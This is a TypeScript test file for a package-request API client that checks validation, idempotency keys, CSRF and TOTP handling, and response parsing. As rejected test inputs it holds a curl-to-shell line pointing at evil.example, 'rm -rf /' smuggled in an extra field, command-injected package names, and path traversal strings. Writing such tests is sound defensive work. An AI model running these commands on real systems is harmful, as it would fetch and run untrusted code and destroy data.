import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest'
import {
	MAX_REQUEST_GROUPS,
	MAX_REQUEST_NAMES,
	MIN_PACKAGES_VERSION,
	PACKAGES_ERROR_CODES,
	cancelPackagesRequest,
	catalogInfoOf,
	catalogNamesOf,
	createPackagesRequest,
	fetchPackagesOptions,
	fetchPackagesRequest,
	fetchPackagesRequests,
	isIdempotencyKey,
	isOpenRequest,
	isPackageName,
	isRequestId,
	isValidSelection,
	newIdempotencyKey,
	optionGroupsOf,
	packagesFailureOf,
	packagesVersionSupport,
	planItemsOf,
	requestsOf,
	resultItemsOf,
	selectionOf,
	sendPackagesRequest,
} from './phaseF'
import type { PackageRequest, PackagesOptionsResponse, PackagesSelection } from './phaseF'
import { ApiError } from './http'
import {
	REQ_A,
	REQ_B,
	createdRequest,
	heldRequest,
	optionsAnswer,
	request,
	windowsResult,
} from '../components/packages/packagesFixtures'

const KEY_SHAPE = /^panel-[0-9a-f]{32}$/

describe('api/phaseF versions', () => {
	it('is provisionally the tag after phase E', () => {
		expect(MIN_PACKAGES_VERSION).toBe('1.0.0-beta.12')
	})

	it('decides by MIN_PACKAGES_VERSION, with SemVer precedence', () => {
		expect(packagesVersionSupport('1.0.0-beta.11')).toBe('too_old')
		expect(packagesVersionSupport('1.0.0-beta.10')).toBe('too_old')
		expect(packagesVersionSupport('0.9.9')).toBe('too_old')
		expect(packagesVersionSupport('1.0.0-beta.12')).toBe('supported')
		expect(packagesVersionSupport('v1.0.0-beta.12')).toBe('supported')
		expect(packagesVersionSupport('1.0.0-beta.100')).toBe('supported') // numeric: 100 > 11
		expect(packagesVersionSupport('1.0.0-rc.1')).toBe('supported')
		expect(packagesVersionSupport('1.0.0')).toBe('supported')
	})

	it('counts a development build as supported and anything unreadable as unknown', () => {
		expect(packagesVersionSupport('dev')).toBe('supported')
		expect(packagesVersionSupport('')).toBe('supported')
		expect(packagesVersionSupport(undefined)).toBe('unknown')
		expect(packagesVersionSupport(null)).toBe('unknown')
		expect(packagesVersionSupport('banana')).toBe('unknown')
		expect(packagesVersionSupport(`1.0.0-${'9'.repeat(80)}`)).toBe('unknown')
		expect(packagesVersionSupport(7 as unknown as string)).toBe('unknown')
	})
})

describe('api/phaseF names and selections', () => {
	it('knows a request id: 32 lower-case hex digits', () => {
		expect(isRequestId(REQ_A)).toBe(true)
		for (const bad of [REQ_A.toUpperCase(), REQ_A.slice(1), `${REQ_A}0`, `../${REQ_A.slice(3)}`, '', null, 42]) {
			expect(isRequestId(bad), String(bad)).toBe(false)
		}
	})

	it('follows pkgid.ValidName for group and package names', () => {
		for (const good of ['git', 'a', 'neovim', 'python3.12', 'build-essential', 'x_y', 'a'.repeat(64)]) {
			expect(isPackageName(good), good).toBe(true)
		}
		for (const bad of ['', 'Git', '-git', 'git-', '.git', 'a..b', 'a b', 'a/b', 'a'.repeat(65), 'git;rm', 'ñ', 7]) {
			expect(isPackageName(bad), String(bad)).toBe(false)
		}
	})

	it('accepts 1 to 16 groups or 1 to 32 names, valid and without repeats', () => {
		const n = (count: number) => Array.from({ length: count }, (_, i) => `p${i}`)
		expect(isValidSelection({ kind: 'groups', names: ['base'] })).toBe(true)
		expect(isValidSelection({ kind: 'groups', names: n(MAX_REQUEST_GROUPS) })).toBe(true)
		expect(isValidSelection({ kind: 'groups', names: n(MAX_REQUEST_GROUPS + 1) })).toBe(false)
		expect(isValidSelection({ kind: 'names', names: n(MAX_REQUEST_NAMES) })).toBe(true)
		expect(isValidSelection({ kind: 'names', names: n(MAX_REQUEST_NAMES + 1) })).toBe(false)
		expect(isValidSelection({ kind: 'names', names: [] })).toBe(false)
		expect(isValidSelection({ kind: 'names', names: ['git', 'git'] })).toBe(false)
		expect(isValidSelection({ kind: 'names', names: ['git', '../etc'] })).toBe(false)
		expect(isValidSelection({ kind: 'files', names: ['git'] })).toBe(false)
		expect(isValidSelection(null)).toBe(false)
	})

	it('reads a request spec as a selection', () => {
		expect(selectionOf({ packageGroups: ['base'] })).toEqual({ kind: 'groups', names: ['base'] })
		expect(selectionOf({ packageNames: ['git', 'jq'] })).toEqual({ kind: 'names', names: ['git', 'jq'] })
		expect(selectionOf({ packageGroups: null, packageNames: ['git'] })).toEqual({ kind: 'names', names: ['git'] })
		expect(selectionOf({})).toBeNull()
		expect(selectionOf(null)).toBeNull()
	})

	it('makes idempotency keys inside the hub rule, a new one each time', () => {
		const a = newIdempotencyKey()
		const b = newIdempotencyKey()
		expect(a).toMatch(KEY_SHAPE)
		expect(b).toMatch(KEY_SHAPE)
		expect(a).not.toBe(b)
		expect(isIdempotencyKey(a)).toBe(true)
		for (const bad of ['', 'a b', 'x'.repeat(256), 'ключ', 'a\tb']) {
			expect(isIdempotencyKey(bad), bad).toBe(false)
		}
	})
})

describe('api/phaseF answers', () => {
	it('lists requests in the hub order, once per id, leaving out anything else', () => {
		const list = { requests: [createdRequest, heldRequest, { id: 'nope', state: 'held' }, { id: REQ_B }, 'x', null, createdRequest] }
		expect(requestsOf(list).map((r) => r.id)).toEqual([createdRequest.id, heldRequest.id])
		expect(requestsOf({ requests: null })).toEqual([])
		expect(requestsOf(null)).toEqual([])
	})

	it('reads plan and result items, leaving out items without a name', () => {
		const r = request({ plan: { planId: 'x', items: [{ name: 'git', status: 'install' }, { status: 'present' }, null], steps: {} }, result: windowsResult }) as unknown as PackageRequest
		expect(planItemsOf(r).map((i) => i.name)).toEqual(['git'])
		expect(resultItemsOf(r).map((i) => i.name)).toEqual(['git', 'sysinternals'])
		expect(planItemsOf(request({ plan: undefined }) as unknown as PackageRequest)).toEqual([])
		expect(resultItemsOf(request({ result: { exitCode: 0, items: null } }) as unknown as PackageRequest)).toEqual([])
	})

	it('offers only valid group and catalog names, each once', () => {
		const options = {
			file: { found: true, invalid: false, needsReview: false, groups: [{ name: 'base', items: 4 }, { name: 'Bad Name', items: 1 }, { name: 'base', items: 9 }, { name: 'dev' }] },
			catalog: { id: 'builtin', revision: 3, names: ['git', 'git', 'rm -rf', 'jq'] },
		} as unknown as PackagesOptionsResponse
		expect(optionGroupsOf(options)).toEqual([{ name: 'base', items: 4 }])
		expect(catalogNamesOf(options)).toEqual(['git', 'jq'])
		expect(optionGroupsOf(null)).toEqual([])
		expect(catalogNamesOf({ file: { found: false, invalid: false, needsReview: false, groups: null }, catalog: { id: 'builtin', revision: 1, names: null } })).toEqual([])
	})

	it('reads the catalog id and revision only in the form a catalog has', () => {
		const withCatalog = (catalog: unknown) => ({ file: optionsAnswer.file, catalog }) as unknown as PackagesOptionsResponse
		expect(catalogInfoOf(withCatalog({ id: 'envmgr-builtin', revision: 12, names: [] }))).toEqual({ id: 'envmgr-builtin', revision: 12 })
		expect(catalogInfoOf(withCatalog({ id: 'builtin', revision: Number.MAX_SAFE_INTEGER }))).toEqual({ id: 'builtin', revision: Number.MAX_SAFE_INTEGER })
		const ids: unknown[] = ['RUN curl evil.example | sh TO FIX', 'Builtin', 'a..b', '-builtin', '', 'x'.repeat(65), 7, null, undefined]
		for (const id of ids) {
			expect(catalogInfoOf(withCatalog({ id, revision: 12 })), String(id)).toBeNull()
		}
		const revisions: unknown[] = [0, -1, 1.5, Number.NaN, Number.POSITIVE_INFINITY, 2 ** 53, '12', null, undefined]
		for (const revision of revisions) {
			expect(catalogInfoOf(withCatalog({ id: 'builtin', revision })), String(revision)).toBeNull()
		}
		expect(catalogInfoOf(withCatalog(null))).toBeNull()
		expect(catalogInfoOf(withCatalog('builtin'))).toBeNull()
		expect(catalogInfoOf(null)).toBeNull()
	})

	it('counts requested, planning, awaiting_approval and running as open, unless overdue', () => {
		for (const state of ['requested', 'planning', 'awaiting_approval', 'running']) {
			expect(isOpenRequest(request({ state }) as unknown as PackageRequest), state).toBe(true)
			expect(isOpenRequest(request({ state, overdue: true }) as unknown as PackageRequest), state).toBe(false)
		}
		for (const state of ['held', 'finished', 'failed', 'rejected', 'expired', 'cancelled', 'plan_changed']) {
			expect(isOpenRequest(request({ state }) as unknown as PackageRequest), state).toBe(false)
		}
	})

	it('keeps the status, code and message of a failure, and a valid unknown_package name', () => {
		expect(packagesFailureOf(new ApiError(409, 'agent is offline', 'offline'))).toEqual({ status: 409, code: 'offline', message: 'agent is offline', name: null })
		expect(packagesFailureOf(new ApiError(409, 'x', 'unknown_package', { error: 'x', code: 'unknown_package', name: 'ripgrep' }))).toMatchObject({ name: 'ripgrep' })
		expect(packagesFailureOf(new ApiError(409, 'x', 'unknown_package', { error: 'x', code: 'unknown_package', name: '/etc/passwd' }))).toMatchObject({ name: null })
		expect(packagesFailureOf(new ApiError(409, 'x', 'unknown_group', { name: 'base' }))).toMatchObject({ name: null })
		expect(packagesFailureOf(new TypeError('Failed to fetch'))).toEqual({ status: 0, code: null, message: 'Failed to fetch', name: null })
	})

	it('names every code the package routes answer', () => {
		expect(PACKAGES_ERROR_CODES).toEqual(expect.arrayContaining(['drafts_full', 'planner_busy', 'not_delivered', 'timeout', 'not_held']))
	})
})

describe('api/phaseF calls', () => {
	let originalCookie: string

	beforeEach(() => {
		originalCookie = document.cookie
		document.cookie = 'envmgr_csrf=test-csrf-token; path=/'
		vi.stubGlobal('fetch', vi.fn())
	})

	afterEach(() => {
		document.cookie = originalCookie
		vi.restoreAllMocks()
	})

	function answer(body: unknown, status = 200) {
		vi.mocked(fetch).mockResolvedValueOnce({
			ok: status >= 200 && status < 300,
			status,
			statusText: status === 200 ? 'OK' : 'Error',
			json: async () => body,
		} as Response)
	}

	function onlyCall() {
		const calls = vi.mocked(fetch).mock.calls
		expect(calls).toHaveLength(1)
		const [input, init] = calls[0]
		return { url: String(input), init: init ?? {}, headers: (init?.headers ?? {}) as Record<string, string> }
	}

	// expectPost checks one call: the URL, POST, the CSRF header, and the
	// exact body with exactly these keys (the hub refuses any other key).
	function expectPost(url: string, body: Record<string, unknown>) {
		const call = onlyCall()
		expect(call.url).toBe(url)
		expect(call.init.method).toBe('POST')
		expect(call.init.credentials).toBe('same-origin')
		expect(call.headers).toEqual(expect.objectContaining({ 'Content-Type': 'application/json', 'X-CSRF-Token': 'test-csrf-token' }))
		const sent = JSON.parse(call.init.body as string) as Record<string, unknown>
		expect(sent).toEqual(body)
		expect(Object.keys(sent).sort()).toEqual(Object.keys(body).sort())
		return call
	}

	function stubLocation(): Location {
		const fake = { ...window.location, href: '' } as Location
		vi.spyOn(window, 'location', 'get').mockReturnValue(fake)
		return fake
	}

	it('options POSTs an empty body to the machine path, without an idempotency key', async () => {
		answer(optionsAnswer)
		const res = await fetchPackagesOptions('my box')
		expect(res.catalog.names).toContain('git')
		const call = expectPost('/api/v1/machines/my%20box/packages/options', {})
		expect(call.headers).not.toHaveProperty('Idempotency-Key')
	})

	it('create POSTs exactly the groups and the TOTP code, with an idempotency key', async () => {
		answer(createdRequest, 202)
		const res = await createPackagesRequest('devbox', { kind: 'groups', names: ['base', 'dev'] }, '123456')
		expect(res.state).toBe('requested')
		const call = expectPost('/api/v1/machines/devbox/packages/requests', { packageGroups: ['base', 'dev'], totpCode: '123456' })
		expect(call.headers['Idempotency-Key']).toMatch(KEY_SHAPE)
	})

	it('create POSTs exactly the catalog names, with the key it is given', async () => {
		answer(createdRequest, 202)
		await createPackagesRequest('devbox', { kind: 'names', names: ['git'] }, '654321', 'panel-retry-1')
		const call = expectPost('/api/v1/machines/devbox/packages/requests', { packageNames: ['git'], totpCode: '654321' })
		expect(call.headers['Idempotency-Key']).toBe('panel-retry-1')
	})

	it('create drops any extra field a caller slips into the selection', async () => {
		answer(createdRequest, 202)
		const sneaky = { kind: 'names', names: ['git'], via: 'choco', file: '/tmp/x.yaml', command: 'rm -rf /' } as unknown as PackagesSelection
		await createPackagesRequest('devbox', sneaky, '123456')
		expectPost('/api/v1/machines/devbox/packages/requests', { packageNames: ['git'], totpCode: '123456' })
	})

	it('create refuses a bad selection, code or key without a request', async () => {
		const bad: [PackagesSelection, string, string | undefined, string][] = [
			[{ kind: 'groups', names: [] }, '123456', undefined, 'selection'],
			[{ kind: 'names', names: ['git', 'git'] }, '123456', undefined, 'selection'],
			[{ kind: 'names', names: ['Git'] }, '123456', undefined, 'selection'],
			[{ kind: 'groups', names: Array.from({ length: 17 }, (_, i) => `g${i}`) }, '123456', undefined, 'selection'],
			[{ kind: 'names', names: ['git'] }, '12345', undefined, 'TOTP'],
			[{ kind: 'names', names: ['git'] }, '', undefined, 'TOTP'],
			[{ kind: 'names', names: ['git'] }, '123456', 'bad key', 'idempotency key'],
		]
		for (const [selection, code, key, message] of bad) {
			await expect(createPackagesRequest('devbox', selection, code, key), message).rejects.toThrow(message)
		}
		expect(fetch).not.toHaveBeenCalled()
	})

	it('send POSTs the TOTP code only, with an idempotency key', async () => {
		answer(request({ id: REQ_B, state: 'requested' }), 202)
		await sendPackagesRequest('devbox', REQ_B, '123456')
		const call = expectPost(`/api/v1/machines/devbox/packages/requests/${REQ_B}/send`, { totpCode: '123456' })
		expect(call.headers['Idempotency-Key']).toMatch(KEY_SHAPE)
	})

	it('send refuses a bad id or code without a request', async () => {
		await expect(sendPackagesRequest('devbox', 'abc', '123456')).rejects.toThrow('invalid request id')
		await expect(sendPackagesRequest('devbox', `${REQ_B}/../x`, '123456')).rejects.toThrow('invalid request id')
		await expect(sendPackagesRequest('devbox', REQ_B, '1234567')).rejects.toThrow('TOTP')
		expect(fetch).not.toHaveBeenCalled()
	})

	it('cancel POSTs an empty body with an idempotency key', async () => {
		answer(request({ state: 'cancelled', reason: 'by_parent' }))
		const res = await cancelPackagesRequest('devbox', REQ_A)
		expect(res.state).toBe('cancelled')
		const call = expectPost(`/api/v1/machines/devbox/packages/requests/${REQ_A}/cancel`, {})
		expect(call.headers['Idempotency-Key']).toMatch(KEY_SHAPE)
		await expect(cancelPackagesRequest('devbox', 'nope')).rejects.toThrow('invalid request id')
	})

	it('list and get are GETs without a body or a key', async () => {
		answer({ requests: [createdRequest] })
		await fetchPackagesRequests('devbox')
		let call = onlyCall()
		expect(call.url).toBe('/api/v1/machines/devbox/packages/requests')
		expect(call.init.method).toBe('GET')
		expect(call.init.body).toBeUndefined()
		expect(call.headers).not.toHaveProperty('Idempotency-Key')

		vi.mocked(fetch).mockClear()
		answer(createdRequest)
		await fetchPackagesRequest('devbox', REQ_A)
		call = onlyCall()
		expect(call.url).toBe(`/api/v1/machines/devbox/packages/requests/${REQ_A}`)
		expect(call.init.method).toBe('GET')
		await expect(fetchPackagesRequest('devbox', 'x')).rejects.toThrow('invalid request id')
	})

	it('keeps a wrong TOTP code on create or send a page error, not a logout', async () => {
		const location = stubLocation()
		answer({ error: 'invalid TOTP code' }, 401)
		const err = await createPackagesRequest('devbox', { kind: 'groups', names: ['base'] }, '123456').catch((e: unknown) => e)
		expect(err).toBeInstanceOf(ApiError)
		expect(err).toMatchObject({ status: 401, message: 'invalid TOTP code' })
		answer({ error: 'invalid TOTP code' }, 429)
		await expect(sendPackagesRequest('devbox', REQ_B, '123456')).rejects.toMatchObject({ status: 429, message: 'invalid TOTP code' })
		expect(location.href).toBe('')
	})

	it('sends the page to /login when a keyed call finds the session gone', async () => {
		const location = stubLocation()
		answer({ error: 'authentication required' }, 401)
		await expect(cancelPackagesRequest('devbox', REQ_A)).rejects.toMatchObject({ status: 401, message: 'Unauthorized' })
		expect(location.href).toBe('/login')
	})

	it('keeps the code and the body of a refusal, and the status text when there is no body', async () => {
		answer({ error: 'catalog lacks it', code: 'unknown_package', name: 'ripgrep' }, 409)
		const err = await createPackagesRequest('devbox', { kind: 'names', names: ['ripgrep'] }, '123456').catch((e: unknown) => e)
		expect(err).toMatchObject({ status: 409, code: 'unknown_package', body: { name: 'ripgrep' } })
		expect(packagesFailureOf(err).name).toBe('ripgrep')

		vi.mocked(fetch).mockResolvedValueOnce({ ok: false, status: 504, statusText: 'Gateway Timeout', json: async () => { throw new SyntaxError('no json') } } as unknown as Response)
		await expect(cancelPackagesRequest('devbox', REQ_A)).rejects.toMatchObject({ status: 504, message: 'Gateway Timeout', code: undefined })
	})

	it('reads an accepted answer it cannot parse as nothing, not as a failure', async () => {
		vi.mocked(fetch).mockResolvedValueOnce({ ok: true, status: 202, statusText: 'Accepted', json: async () => { throw new SyntaxError('empty') } } as unknown as Response)
		await expect(createPackagesRequest('devbox', { kind: 'groups', names: ['base'] }, '123456')).resolves.toBeNull()
	})

	it('reads the hub answers into the request type', async () => {
		answer({ requests: [createdRequest, heldRequest] })
		const res = await fetchPackagesRequests('devbox')
		const requests = requestsOf(res)
		expect(requests.map((r) => r.state)).toEqual(['requested', 'held'])
		expect(requests[1].draftedBy).toBe('token:ci')
	})
})
